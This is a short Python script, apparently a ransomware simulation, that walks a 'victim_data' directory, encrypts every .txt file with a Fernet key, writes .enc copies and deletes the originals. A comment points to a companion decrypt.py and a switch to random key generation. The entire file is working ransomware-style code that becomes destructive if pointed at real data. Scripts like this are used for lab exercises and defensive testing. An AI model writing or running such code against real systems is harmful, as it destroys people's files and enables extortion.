# no changes required for this script

import os
from pathlib import Path
from cryptography.fernet import Fernet

# Target directory
DATA_DIR = Path(__file__).resolve().parents[1] / "victim_data"
KEY_FILE = Path(__file__).resolve().parent / "key.key"
ENCRYPTED_EXT = ".enc"

def generate_key():
    key = Fernet.generate_key()
    with open(KEY_FILE, "wb") as key_file:
        key_file.write(key)
    return key

def load_key():
    return open(KEY_FILE, "rb").read()

def encrypt_file(file_path, fernet):
    with open(file_path, "rb") as file:
        data = file.read()
    encrypted = fernet.encrypt(data)
    with open(str(file_path) + ENCRYPTED_EXT, "wb") as file:
        file.write(encrypted)
    os.remove(file_path)

def main():
#    key = generate_key() -> enable this line and update decrypt.py for random key generation
    key = load_key()
    fernet = Fernet(key)

    for root, _, files in os.walk(DATA_DIR):
        for file in files:
            if file.endswith(".txt"):
                full_path = Path(root) / file
                encrypt_file(full_path, fernet)
                print(f"[+] Encrypted: {full_path}")

if __name__ == "__main__":
    main()
